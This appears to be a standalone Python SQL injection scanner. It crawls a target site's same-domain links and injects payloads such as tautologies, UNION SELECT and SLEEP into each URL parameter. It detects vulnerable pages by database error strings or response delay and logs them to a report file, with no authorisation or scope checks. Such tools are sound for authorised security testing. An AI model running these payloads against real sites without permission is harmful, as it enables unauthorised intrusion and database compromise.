# SQL-Injection-Scanner
import requests
import time
import re
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, parse_qs
from concurrent.futures import ThreadPoolExecutor

# -----------------------------
# Configuration
# -----------------------------
MAX_THREADS = 5
DELAY = 1  # seconds between requests

payloads = [
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "' OR 1=1 --",
    "' UNION SELECT NULL,NULL --",
    "' AND SLEEP(5) --"
]

error_patterns = [
    "SQL syntax",
    "mysql_fetch",
    "ORA-",
    "SQLite error",
    "PostgreSQL ERROR"
]

visited = set()
vulnerabilities = []

# -----------------------------
# SQLi Testing Function
# -----------------------------
def test_parameter(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    params[param] = payload

    start_time = time.time()
    response = requests.get(url.split("?")[0], params=params)
    response_time = time.time() - start_time

    # Error-based detection
    for pattern in error_patterns:
        if re.search(pattern, response.text, re.IGNORECASE):
            return "Error-Based"

    # Time-based detection
    if response_time > 4:
        return "Time-Based"

    return None

# -----------------------------
# Scan URL
# -----------------------------
def scan_url(url):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    for param in params:
        for payload in payloads:
            result = test_parameter(url, param, payload)
            if result:
                print(f"[!] Vulnerable: {url} | Param: {param} | Type: {result}")
                vulnerabilities.append({
                    "url": url,
                    "parameter": param,
                    "payload": payload,
                    "type": result,
                    "time": time.strftime("%Y-%m-%d %H:%M:%S")
                })
            time.sleep(DELAY)

# -----------------------------
# Crawler
# -----------------------------
def crawl(url):
    if url in visited:
        return
    visited.add(url)

    try:
        response = requests.get(url)
    except:
        return

    scan_url(url)

    soup = BeautifulSoup(response.text, "html.parser")
    for link in soup.find_all("a", href=True):
        full_url = urljoin(url, link["href"])
        if urlparse(full_url).netloc == urlparse(url).netloc:
            crawl(full_url)

# -----------------------------
# Main
# -----------------------------
target = input("Enter target URL: ")

with ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
    executor.submit(crawl, target)

# Save Report
with open("sqli_report.txt", "w") as f:
    for v in vulnerabilities:
        f.write(str(v) + "\n")

print("Scan Completed. Report saved as sqli_report.txt")
